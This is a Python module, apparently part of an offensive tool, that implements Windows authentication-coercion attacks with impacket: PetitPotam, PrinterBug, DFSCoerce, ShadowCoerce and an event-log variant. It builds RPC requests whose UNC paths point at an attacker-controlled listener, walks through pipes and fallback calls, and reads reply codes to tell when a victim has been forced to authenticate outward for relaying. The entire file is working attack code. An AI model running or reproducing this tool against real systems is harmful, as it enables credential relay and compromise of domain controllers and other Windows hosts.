from __future__ import annotations

from collections.abc import Callable
from contextlib import suppress
from dataclasses import dataclass, field

from impacket import nt_errors, system_errors
from impacket.dcerpc.v5 import even, rprn
from impacket.dcerpc.v5.dtypes import (
    BOOL,
    DWORD,
    LONG,
    LPBYTE,
    LPWSTR,
    NULL,
    PCHAR,
    RPC_SID,
    ULONG,
    USHORT,
    WSTR,
)
from impacket.dcerpc.v5.ndr import (
    NDRCALL,
    NDRPOINTER,
    NDRPOINTERNULL,
    NDRSTRUCT,
    NDRUniConformantArray,
)
from impacket.dcerpc.v5.rpcrt import DCERPCException
from impacket.nmb import NetBIOSTimeout
from impacket.uuid import uuidtup_to_bin

from ce2t.exceptions import ConfigurationError
from ce2t.transport.rpc_worker import dynamic_endpoint, error_code, error_text, smb_rpc, tcp_rpc

# MS-EFSR 2.1: the dedicated endpoint, then the interface exposed through other pipes.
EFSR_DEDICATED = uuidtup_to_bin(("df1941c5-fe89-4e79-bf10-463657acf44d", "1.0"))
EFSR_SHARED = uuidtup_to_bin(("c681d488-d850-11d0-8c52-00c04fd90f7e", "1.0"))
EFSR_TCP = uuidtup_to_bin(("df1941c5-fe89-4e79-bf10-463657acf44d", "0.0"))
DFSNM_INTERFACE = uuidtup_to_bin(("4fc742e0-4a10-11cf-8273-00aa004ae673", "3.0"))
FSRVP_INTERFACE = uuidtup_to_bin(("a8e0653c-2744-4389-a61d-7373df8b2292", "3.0"))
# Not a named pipe: the interface's own TCP endpoint, which the mapper on 135 names.
DYNAMIC = "[dcerpc]"
METHODS = ("petitpotam", "printerbug", "dfscoerce", "shadowcoerce", "mseven")
# Access denied arrives two ways: as an RPC runtime fault, which impacket renders
# rpc_s_access_denied, or as a call's own status, which it renders ERROR_ACCESS_DENIED.
# Both mean the victim refused at that layer, so a method that cares lists both.
ACCESS_DENIED = ("rpc_s_access_denied", "ERROR_ACCESS_DENIED")
# "I looked for that path and could not reach it", the clearest sign a coercion fired.
# It arrives as a Win32 code or as its NT-status twin depending on which layer answered
# -- a domain controller's event log service reports the latter -- so both are listed.
BAD_NETWORK_PATH = ("ERROR_BAD_NETPATH", "STATUS_BAD_NETWORK_PATH")


class DCERPCSessionError(DCERPCException):  # type: ignore[misc]
    """The reply type impacket raises for the calls declared in this module.

    impacket looks this name up in the module that declares a call, so without it the
    calls below answer with a bare DCERPCException. That matters for the text as well as
    the type: the base class renders only RPC runtime faults, so a status such as
    ERROR_BAD_NETPATH would arrive as "unknown error code" and no marker could match it.
    """

    def __str__(self) -> str:
        code = self.error_code
        for table in (system_errors.ERROR_MESSAGES, nt_errors.ERROR_MESSAGES):
            if code in table:
                name, description = table[code][0], table[code][1]
                return f"DCERPC SessionError: code: 0x{code:x} - {name} - {description}"
        return str(super().__str__())


@dataclass(frozen=True, slots=True)
class CoercionAttempt:
    """One method's attempt. `coerced` means a call fired, not merely that it was sent."""

    method: str
    coerced: bool
    detail: str


@dataclass(frozen=True, slots=True)
class _Target:
    """What a call needs to address the listener; `dce` is bound to the victim."""

    listener: str
    victim: str
    dce: object


@dataclass(frozen=True, slots=True)
class _Method:
    """One coercion method: where to bind, what to send, and how to read the replies."""

    name: str
    pipes: tuple[str, ...]
    interface: Callable[[str], bytes]
    calls: tuple[tuple[str, Callable[[_Target], NDRCALL]], ...]
    fired: tuple[str, ...]
    refused: tuple[str, ...] = ()
    start_efs: bool = field(default=False)
    privacy: bool = field(default=True)


# --------------------------------------------------------------------------- MS-EFSR


class EfsRpcOpenFileRaw(NDRCALL):  # type: ignore[misc]
    """MS-EFSR 3.1.4.2.1."""

    opnum = 0
    structure = (("FileName", WSTR), ("Flags", LONG))


class EfsRpcOpenFileRawResponse(NDRCALL):  # type: ignore[misc]
    structure = ()


class EfsRpcEncryptFileSrv(NDRCALL):  # type: ignore[misc]
    """MS-EFSR 3.1.4.2.6."""

    opnum = 4
    structure = (("FileName", WSTR),)


class EfsRpcEncryptFileSrvResponse(NDRCALL):  # type: ignore[misc]
    structure = ()


class EfsRpcDecryptFileSrv(NDRCALL):  # type: ignore[misc]
    """MS-EFSR 3.1.4.2.7."""

    opnum = 5
    structure = (("FileName", WSTR), ("OpenFlag", ULONG))


class EfsRpcDecryptFileSrvResponse(NDRCALL):  # type: ignore[misc]
    structure = ()


class EfsRpcQueryUsersOnFile(NDRCALL):  # type: ignore[misc]
    """MS-EFSR 3.1.4.2.8."""

    opnum = 6
    structure = (("FileName", WSTR),)


class EfsRpcQueryUsersOnFileResponse(NDRCALL):  # type: ignore[misc]
    structure = ()


class EfsRpcQueryRecoveryAgents(NDRCALL):  # type: ignore[misc]
    """MS-EFSR 3.1.4.2.9."""

    opnum = 7
    structure = (("FileName", WSTR),)


class EfsRpcQueryRecoveryAgentsResponse(NDRCALL):  # type: ignore[misc]
    structure = ()


class EFS_HASH_BLOB(NDRSTRUCT):  # type: ignore[misc]
    structure = (("Data", DWORD), ("cbData", PCHAR))


class ENCRYPTION_CERTIFICATE_HASH(NDRSTRUCT):  # type: ignore[misc]
    structure = (
        ("Length", DWORD),
        ("SID", RPC_SID),
        ("Hash", EFS_HASH_BLOB),
        ("Display", LPWSTR),
    )


class ENCRYPTION_CERTIFICATE_HASH_LIST(NDRSTRUCT):  # type: ignore[misc]
    align = 1
    structure = (("Cert", DWORD), ("Users", ENCRYPTION_CERTIFICATE_HASH))


class ENCRYPTION_CERTIFICATE_LIST(NDRSTRUCT):  # type: ignore[misc]
    structure = (("nUsers", DWORD), ("Users", ENCRYPTION_CERTIFICATE_HASH))


class EfsRpcRemoveUsersFromFile(NDRCALL):  # type: ignore[misc]
    """MS-EFSR 3.1.4.2.10."""

    opnum = 8
    structure = (("FileName", WSTR), ("Users", ENCRYPTION_CERTIFICATE_HASH_LIST))


class EfsRpcRemoveUsersFromFileResponse(NDRCALL):  # type: ignore[misc]
    structure = ()


class EfsRpcAddUsersToFile(NDRCALL):  # type: ignore[misc]
    """MS-EFSR 3.1.4.2.11."""

    opnum = 9
    structure = (("FileName", WSTR), ("EncryptionCertificates", ENCRYPTION_CERTIFICATE_LIST))


class EfsRpcAddUsersToFileResponse(NDRCALL):  # type: ignore[misc]
    structure = ()


class EfsRpcFileKeyInfo(NDRCALL):  # type: ignore[misc]
    """MS-EFSR 3.1.4.2.12."""

    opnum = 12
    structure = (("FileName", WSTR), ("InfoClass", DWORD))


class EfsRpcFileKeyInfoResponse(NDRCALL):  # type: ignore[misc]
    structure = ()


class EFS_RPC_BLOB(NDRSTRUCT):  # type: ignore[misc]
    structure = (("Data", DWORD), ("cbData", PCHAR))


class EfsRpcDuplicateEncryptionInfoFile(NDRCALL):  # type: ignore[misc]
    """MS-EFSR 3.1.4.2.13."""

    opnum = 13
    structure = (
        ("SrcFileName", WSTR),
        ("DestFileName", WSTR),
        ("dwCreationDisposition", DWORD),
        ("dwAttributes", DWORD),
        ("RelativeSD", EFS_RPC_BLOB),
        ("bInheritHandle", BOOL),
    )


class EfsRpcDuplicateEncryptionInfoFileResponse(NDRCALL):  # type: ignore[misc]
    structure = ()


class EfsRpcAddUsersToFileEx(NDRCALL):  # type: ignore[misc]
    """MS-EFSR 3.1.4.2.15; Reserved must be null."""

    opnum = 15
    structure = (
        ("dwFlags", DWORD),
        ("Reserved", NDRPOINTERNULL),
        ("FileName", WSTR),
        ("EncryptionCertificates", ENCRYPTION_CERTIFICATE_LIST),
    )


class EfsRpcAddUsersToFileExResponse(NDRCALL):  # type: ignore[misc]
    structure = ()


# -------------------------------------------------------------------------- MS-DFSNM


class NetrDfsAddStdRoot(NDRCALL):  # type: ignore[misc]
    """MS-DFSNM 3.1.4.1.12."""

    opnum = 12
    structure = (
        ("ServerName", WSTR),
        ("RootShare", WSTR),
        ("Comment", WSTR),
        ("ApiFlags", DWORD),
    )


class NetrDfsAddStdRootResponse(NDRCALL):  # type: ignore[misc]
    structure = ()


class NetrDfsRemoveStdRoot(NDRCALL):  # type: ignore[misc]
    """MS-DFSNM 3.1.4.1.13."""

    opnum = 13
    structure = (("ServerName", WSTR), ("RootShare", WSTR), ("ApiFlags", DWORD))


class NetrDfsRemoveStdRootResponse(NDRCALL):  # type: ignore[misc]
    structure = ()


class NetrDfsManagerInitialize(NDRCALL):  # type: ignore[misc]
    """MS-DFSNM 3.1.4.1.14; Flags must be zero."""

    opnum = 14
    structure = (("ServerName", WSTR), ("Flags", DWORD))


class NetrDfsManagerInitializeResponse(NDRCALL):  # type: ignore[misc]
    structure = ()


class NetrDfsAddStdRootForced(NDRCALL):  # type: ignore[misc]
    """MS-DFSNM 3.1.4.1.15, retired but still answered by some hosts."""

    opnum = 15
    structure = (
        ("ServerName", WSTR),
        ("RootShare", WSTR),
        ("Comment", WSTR),
        ("Share", WSTR),
    )


class NetrDfsAddStdRootForcedResponse(NDRCALL):  # type: ignore[misc]
    structure = ()


class NetrDfsAddRootTarget(NDRCALL):  # type: ignore[misc]
    """MS-DFSNM 3.1.4.1.23."""

    opnum = 23
    structure = (
        ("pDfsPath", LPWSTR),
        ("pTargetPath", LPWSTR),
        ("MajorVersion", ULONG),
        ("pComment", LPWSTR),
        ("NewNamespace", BOOL),
        ("Flags", ULONG),
    )


class NetrDfsAddRootTargetResponse(NDRCALL):  # type: ignore[misc]
    structure = ()


class NetrDfsRemoveRootTarget(NDRCALL):  # type: ignore[misc]
    """MS-DFSNM 3.1.4.1.24."""

    opnum = 24
    structure = (("pDfsPath", LPWSTR), ("pTargetPath", LPWSTR), ("Flags", ULONG))


class NetrDfsRemoveRootTargetResponse(NDRCALL):  # type: ignore[misc]
    structure = ()


# -------------------------------------------------------------------------- MS-FSRVP


class IsPathSupported(NDRCALL):  # type: ignore[misc]
    """MS-FSRVP 3.1.4.1."""

    opnum = 8
    structure = (("ShareName", WSTR),)


class IsPathSupportedResponse(NDRCALL):  # type: ignore[misc]
    structure = ()


class IsPathShadowCopied(NDRCALL):  # type: ignore[misc]
    """MS-FSRVP 3.1.4.2."""

    opnum = 9
    structure = (("ShareName", WSTR),)


class IsPathShadowCopiedResponse(NDRCALL):  # type: ignore[misc]
    structure = ()


# --------------------------------------------------------------------------- MS-RPRN


class PRINTER_HANDLE(NDRSTRUCT):  # type: ignore[misc]
    structure = (("Data", '20s=b""'),)

    def getAlignment(self) -> int:
        return 8 if self._isNDR64 else 4


class USHORT_ARRAY(NDRUniConformantArray):  # type: ignore[misc]
    item = "<H"


class PUSHORT_ARRAY(NDRPOINTER):  # type: ignore[misc]
    referent = (("Data", USHORT_ARRAY),)


class RPC_V2_NOTIFY_OPTIONS_TYPE(NDRSTRUCT):  # type: ignore[misc]
    structure = (
        ("Type", USHORT),
        ("Reserved0", USHORT),
        ("Reserved1", DWORD),
        ("Reserved2", DWORD),
        ("Count", DWORD),
        ("pFields", PUSHORT_ARRAY),
    )


class PRPC_V2_NOTIFY_OPTIONS_TYPE_ARRAY(NDRPOINTER):  # type: ignore[misc]
    referent = (("Data", RPC_V2_NOTIFY_OPTIONS_TYPE),)


class RPC_V2_NOTIFY_OPTIONS(NDRSTRUCT):  # type: ignore[misc]
    structure = (
        ("Version", DWORD),
        ("Reserved", DWORD),
        ("Count", DWORD),
        ("pTypes", PRPC_V2_NOTIFY_OPTIONS_TYPE_ARRAY),
    )


class PRPC_V2_NOTIFY_OPTIONS(NDRPOINTER):  # type: ignore[misc]
    referent = (("Data", RPC_V2_NOTIFY_OPTIONS),)


class RpcRemoteFindFirstPrinterChangeNotification(NDRCALL):  # type: ignore[misc]
    """MS-RPRN 3.1.4.10.3, the call the Ex form replaced; older hosts still take it."""

    opnum = 62
    structure = (
        ("hPrinter", PRINTER_HANDLE),
        ("fdwFlags", DWORD),
        ("fdwOptions", DWORD),
        ("pszLocalMachine", LPWSTR),
        ("dwPrinterLocal", DWORD),
        ("cbBuffer", DWORD),
        ("pBuffer", LPBYTE),
    )


class RpcRemoteFindFirstPrinterChangeNotificationResponse(NDRCALL):  # type: ignore[misc]
    structure = ()


# -------------------------------------------------------------------------- the calls


def _efs_path(listener: str) -> str:
    # A path on the listener, NUL-terminated as the victim's parser expects.
    return f"\\\\{listener}\\test\\Settings.ini\x00"


def _efs_open_file_raw(target: _Target) -> NDRCALL:
    request = EfsRpcOpenFileRaw()
    request["FileName"] = _efs_path(target.listener)
    request["Flags"] = 0
    return request


def _efs_encrypt_file_srv(target: _Target) -> NDRCALL:
    request = EfsRpcEncryptFileSrv()
    request["FileName"] = _efs_path(target.listener)
    return request


def _efs_decrypt_file_srv(target: _Target) -> NDRCALL:
    request = EfsRpcDecryptFileSrv()
    request["FileName"] = _efs_path(target.listener)
    request["OpenFlag"] = 0
    return request


def _efs_query_users_on_file(target: _Target) -> NDRCALL:
    request = EfsRpcQueryUsersOnFile()
    request["FileName"] = _efs_path(target.listener)
    return request


def _efs_query_recovery_agents(target: _Target) -> NDRCALL:
    request = EfsRpcQueryRecoveryAgents()
    request["FileName"] = _efs_path(target.listener)
    return request


def _efs_remove_users_from_file(target: _Target) -> NDRCALL:
    request = EfsRpcRemoveUsersFromFile()
    request["FileName"] = _efs_path(target.listener)
    return request


def _efs_add_users_to_file(target: _Target) -> NDRCALL:
    request = EfsRpcAddUsersToFile()
    request["FileName"] = _efs_path(target.listener)
    return request


def _efs_file_key_info(target: _Target) -> NDRCALL:
    request = EfsRpcFileKeyInfo()
    request["FileName"] = _efs_path(target.listener)
    request["InfoClass"] = 0
    return request


def _efs_duplicate_encryption_info_file(target: _Target) -> NDRCALL:
    request = EfsRpcDuplicateEncryptionInfoFile()
    request["SrcFileName"] = _efs_path(target.listener)
    request["DestFileName"] = _efs_path(target.listener)
    request["dwCreationDisposition"] = 0
    request["dwAttributes"] = 0
    request["RelativeSD"] = EFS_RPC_BLOB()
    request["bInheritHandle"] = 0
    return request


def _efs_add_users_to_file_ex(target: _Target) -> NDRCALL:
    request = EfsRpcAddUsersToFileEx()
    request["dwFlags"] = 0x00000002
    request["FileName"] = _efs_path(target.listener)
    return request


def _dfs_add_std_root_forced(target: _Target) -> NDRCALL:
    request = NetrDfsAddStdRootForced()
    request["ServerName"] = f"{target.listener}\x00"
    request["RootShare"] = "test\x00"
    request["Comment"] = "test\x00"
    request["Share"] = "x:\\test\x00"
    return request


def _dfs_add_root_target(target: _Target) -> NDRCALL:
    request = NetrDfsAddRootTarget()
    request["pDfsPath"] = f"\\\\{target.listener}\\a\x00"
    request["pTargetPath"] = NULL
    request["MajorVersion"] = 0
    request["pComment"] = "test\x00"
    request["NewNamespace"] = 0
    request["Flags"] = 0
    return request


def _dfs_remove_root_target(target: _Target) -> NDRCALL:
    request = NetrDfsRemoveRootTarget()
    request["pDfsPath"] = f"\\\\{target.listener}\\a\x00"
    request["pTargetPath"] = NULL
    request["Flags"] = 0
    return request


def _dfs_manager_initialize(target: _Target) -> NDRCALL:
    request = NetrDfsManagerInitialize()
    request["ServerName"] = f"{target.listener}\x00"
    request["Flags"] = 0
    return request


def _dfs_add_std_root(target: _Target) -> NDRCALL:
    request = NetrDfsAddStdRoot()
    request["ServerName"] = f"{target.listener}\x00"
    request["RootShare"] = "test\x00"
    request["Comment"] = "test\x00"
    request["ApiFlags"] = 0
    return request


def _dfs_remove_std_root(target: _Target) -> NDRCALL:
    request = NetrDfsRemoveStdRoot()
    request["ServerName"] = f"{target.listener}\x00"
    request["RootShare"] = "test\x00"
    request["ApiFlags"] = 0
    return request


def _fsrvp_is_path_shadow_copied(target: _Target) -> NDRCALL:
    request = IsPathShadowCopied()
    request["ShareName"] = f"{target.listener}\x00"
    return request


def _fsrvp_is_path_supported(target: _Target) -> NDRCALL:
    request = IsPathSupported()
    request["ShareName"] = f"{target.listener}\x00"
    return request


def _printer_handle(target: _Target) -> object:
    # Each notification call needs its own handle; the victim closes it on failure.
    handle: object = rprn.hRpcOpenPrinter(target.dce, f"\\\\{target.victim}\x00")["pHandle"]
    return handle


def _printer_notification_ex(target: _Target) -> NDRCALL:
    request = rprn.RpcRemoteFindFirstPrinterChangeNotificationEx()
    request["hPrinter"] = _printer_handle(target)
    request["fdwFlags"] = rprn.PRINTER_CHANGE_ADD_JOB
    request["fdwOptions"] = 0
    request["pszLocalMachine"] = f"\\\\{target.listener}\x00"
    request["dwPrinterLocal"] = 0
    return request


def _printer_notification(target: _Target) -> NDRCALL:
    request = RpcRemoteFindFirstPrinterChangeNotification()
    request["hPrinter"] = _printer_handle(target)
    request["fdwFlags"] = rprn.PRINTER_CHANGE_ADD_JOB
    request["fdwOptions"] = 0
    request["pszLocalMachine"] = f"\\\\{target.listener}\x00"
    request["dwPrinterLocal"] = 0
    request["cbBuffer"] = 0
    request["pBuffer"] = NULL
    return request


def _event_log_backup(target: _Target) -> NDRCALL:
    request = even.ElfrOpenBELW()
    request["UNCServerName"] = NULL
    # The NT object form of a UNC path, as the event log service expects a file name.
    request["BackupFileName"] = f"\\??\\UNC\\{target.listener}\\abcdefgh\\aa"
    request["MajorVersion"] = 1
    request["MinorVersion"] = 1
    return request


_METHODS: dict[str, _Method] = {
    "petitpotam": _Method(
        name="petitpotam",
        # The dedicated endpoint first, then the pipes that expose the same interface.
        pipes=(r"\efsrpc", r"\lsarpc", r"\samr", r"\lsass", r"\netlogon"),
        interface=lambda pipe: EFSR_DEDICATED if pipe == r"\efsrpc" else EFSR_SHARED,
        calls=(
            ("EfsRpcAddUsersToFile", _efs_add_users_to_file),
            ("EfsRpcAddUsersToFileEx", _efs_add_users_to_file_ex),
            ("EfsRpcDecryptFileSrv", _efs_decrypt_file_srv),
            ("EfsRpcDuplicateEncryptionInfoFile", _efs_duplicate_encryption_info_file),
            ("EfsRpcEncryptFileSrv", _efs_encrypt_file_srv),
            ("EfsRpcFileKeyInfo", _efs_file_key_info),
            ("EfsRpcQueryRecoveryAgents", _efs_query_recovery_agents),
            ("EfsRpcQueryUsersOnFile", _efs_query_users_on_file),
            ("EfsRpcRemoveUsersFromFile", _efs_remove_users_from_file),
            # Last: the call CVE-2021-36942 closed, so hosts refuse it while taking others.
            ("EfsRpcOpenFileRaw", _efs_open_file_raw),
        ),
        fired=BAD_NETWORK_PATH,
        refused=(*ACCESS_DENIED, "ERROR_INVALID_NAME"),
        start_efs=True,
    ),
    "printerbug": _Method(
        name="printerbug",
        pipes=(r"\spoolss", DYNAMIC),
        interface=lambda _: rprn.MSRPC_UUID_RPRN,
        calls=(
            ("RpcRemoteFindFirstPrinterChangeNotificationEx", _printer_notification_ex),
            ("RpcRemoteFindFirstPrinterChangeNotification", _printer_notification),
        ),
        fired=(*ACCESS_DENIED, "RPC_S_SERVER_UNAVAILABLE"),
    ),
    "dfscoerce": _Method(
        name="dfscoerce",
        pipes=(r"\netdfs",),
        interface=lambda _: DFSNM_INTERFACE,
        calls=(
            ("NetrDfsAddStdRootForced", _dfs_add_std_root_forced),
            ("NetrDfsAddRootTarget", _dfs_add_root_target),
            ("NetrDfsRemoveRootTarget", _dfs_remove_root_target),
            ("NetrDfsManagerInitialize", _dfs_manager_initialize),
            ("NetrDfsAddStdRoot", _dfs_add_std_root),
            ("NetrDfsRemoveStdRoot", _dfs_remove_std_root),
        ),
        fired=(*ACCESS_DENIED, *BAD_NETWORK_PATH, "RPC_S_INVALID_NET_ADDR"),
        refused=("ERROR_NOT_SUPPORTED",),
        # The DFS namespace service rejects a bind that asks for packet privacy with
        # "authentication type not recognized", and then nothing can be sent at all. It
        # accepts the SMB session's own authentication, which is what nxc's DFSCoerce
        # trigger uses -- alone among its triggers.
        privacy=False,
    ),
    "shadowcoerce": _Method(
        name="shadowcoerce",
        pipes=(r"\Fssagentrpc",),
        interface=lambda _: FSRVP_INTERFACE,
        calls=(
            ("IsPathShadowCopied", _fsrvp_is_path_shadow_copied),
            ("IsPathSupported", _fsrvp_is_path_supported),
        ),
        fired=ACCESS_DENIED,
    ),
    "mseven": _Method(
        name="mseven",
        pipes=(r"\eventlog",),
        interface=lambda _: even.MSRPC_UUID_EVEN,
        calls=(("ElfrOpenBELW", _event_log_backup),),
        fired=(
            *BAD_NETWORK_PATH,
            "STATUS_OBJECT_PATH_NOT_FOUND",
            "STATUS_CONNECTION_DISCONNECTED",
        ),
        refused=("abstract_syntax_not_supported",),
    ),
}


def coerce(
    payload: dict[str, str],
    listener: str,
    *,
    methods: tuple[str, ...] = METHODS,
    stop: Callable[[], bool] = lambda: False,
    announce: Callable[[str], None] = lambda _: None,
) -> tuple[CoercionAttempt, ...]:
    """Try each method against the victim until one authentication arrives or all are spent.

    announce is called with a readable line before and after each attempt, so an operator
    watching a long wait can see which method is being tried and how it answered.
    """
    unknown = [name for name in methods if name not in _METHODS]
    if unknown:
        raise ConfigurationError(
            f"Unknown coercion method(s) {', '.join(unknown)}; choose from {', '.join(METHODS)}"
        )
    attempts: list[CoercionAttempt] = []
    for name in methods:
        if stop():
            break
        announce(f"Coercing with {name}")
        attempt = _attempt(_METHODS[name], payload, listener, stop)
        state = "coerced" if attempt.coerced else "not coerced"
        announce(f"{name}: {state} ({attempt.detail})")
        attempts.append(attempt)
    return tuple(attempts)


def _attempt(
    method: _Method, payload: dict[str, str], listener: str, stop: Callable[[], bool]
) -> CoercionAttempt:
    """Bind each of the method's pipes in turn and send its calls until one fires."""
    if method.start_efs:
        _start_efs(payload)
    notes: list[str] = []
    for pipe in method.pipes:
        if stop():
            break
        dce = _bind(payload, pipe, method.interface(pipe), privacy=method.privacy)
        if isinstance(dce, str):
            notes.append(f"{pipe}: {dce}")
            continue
        try:
            fired, detail = _send(method, dce, payload, listener, stop)
        finally:
            with suppress(Exception):
                dce.disconnect()  # type: ignore[attr-defined]
        if fired:
            return CoercionAttempt(method.name, True, f"{pipe}\\{detail}")
        notes.append(f"{pipe}: {detail}")
    return CoercionAttempt(method.name, False, "; ".join(notes) or "nothing attempted")


def _bind(
    payload: dict[str, str], pipe: str, interface: bytes, *, privacy: bool = True
) -> object | str:
    """Return a bound handle, or a redacted line saying why the interface was unreachable."""
    dce = None
    try:
        # The dynamic endpoint is only reached by methods that want packet privacy.
        if pipe == DYNAMIC:
            _, dce = tcp_rpc(payload, interface)
        else:
            _, dce = smb_rpc(payload, pipe, privacy=privacy)
        dce.connect()
        dce.bind(interface)
    except Exception as exc:  # noqa: BLE001 - impacket raises broadly; the text is redacted
        if dce is not None:
            with suppress(Exception):
                dce.disconnect()
        return error_text("Binding", exc)
    handle: object = dce
    return handle


def _send(
    method: _Method,
    dce: object,
    payload: dict[str, str],
    listener: str,
    stop: Callable[[], bool],
) -> tuple[bool, str]:
    """Send the method's calls on a bound handle, stopping at the first one that fires."""
    target = _Target(listener, payload.get("remote_name") or payload["address"], dce)
    refused: list[str] = []
    unclear: list[str] = []
    for label, build in method.calls:
        if stop():
            break
        try:
            request = build(target)
        except Exception as exc:  # noqa: BLE001 - impacket raises broadly; the text is redacted
            # Preparing the call failed, so the victim never saw the path. Keep this out
            # of the reply markers: opening a printer handle fails with access denied,
            # which as a reply would mean the opposite.
            unclear.append(f"{label} not prepared ({_reply(exc)})")
            continue
        try:
            dce.request(request)  # type: ignore[attr-defined]
        except Exception as exc:  # noqa: BLE001 - the reply code is what classifies it
            if _held_open(exc):
                return True, f"{label} held the call open ({_reply(exc)})"
            text = str(exc)
            if any(marker in text for marker in method.fired):
                return True, f"{label} fired ({_reply(exc)})"
            if any(marker in text for marker in method.refused):
                refused.append(label)
                continue
            unclear.append(f"{label} {_reply(exc)}")
            if _connection_lost(exc):
                # The interface took the bind and then dropped the connection, as the
                # EFSRPC endpoint does on some hosts. Every later call on this pipe
                # would fail the same way, so the pipe is finished, not just unwilling.
                break
            continue
        # Accepted outright: the victim took the path rather than rejecting it.
        return True, f"{label} returned success"
    if unclear:
        return False, f"{len(refused)} refused, {'; '.join(unclear)}"
    return False, f"all {len(refused)} calls refused"


def _held_open(exc: Exception) -> bool:
    """True when the call never came back, which is how a coercion that works behaves.

    A victim that starts resolving our path stops answering the call that asked it to,
    so the read times out. That is the opposite of a failure: with a listener bound the
    authentication has normally already arrived by then, while a victim that declines
    answers promptly with a status instead. Reading the timeout as "nothing happened"
    reports a successful relay as a failed coercion.
    """
    return isinstance(exc, NetBIOSTimeout | TimeoutError)


def _connection_lost(exc: Exception) -> bool:
    """True when the transport failed rather than the interface answering.

    Impacket surfaces a dropped SMB connection as a socket or NetBIOS error carrying no
    protocol status, and as ERROR_DEV_NOT_EXIST once the share is gone. Neither is a
    reply from the victim, so neither says anything about the coercion.
    """
    return error_code(exc) in (None, 0x36)


def _reply(exc: Exception) -> str:
    """Describe a reply without stringifying it: the text may carry protocol material."""
    code = error_code(exc)
    return f"status 0x{code:08x}" if code is not None else type(exc).__name__


def _start_efs(payload: dict[str, str]) -> None:
    """Poke the EFSR endpoint over the mapper, which starts EFS on a host where it is idle.

    A host that has never used EFS does not answer MS-EFSR until something asks the
    mapper for it. Failure is normal and says nothing about the coercion.
    """
    with suppress(Exception):
        dynamic_endpoint(payload["address"], EFSR_TCP, timeout=1)
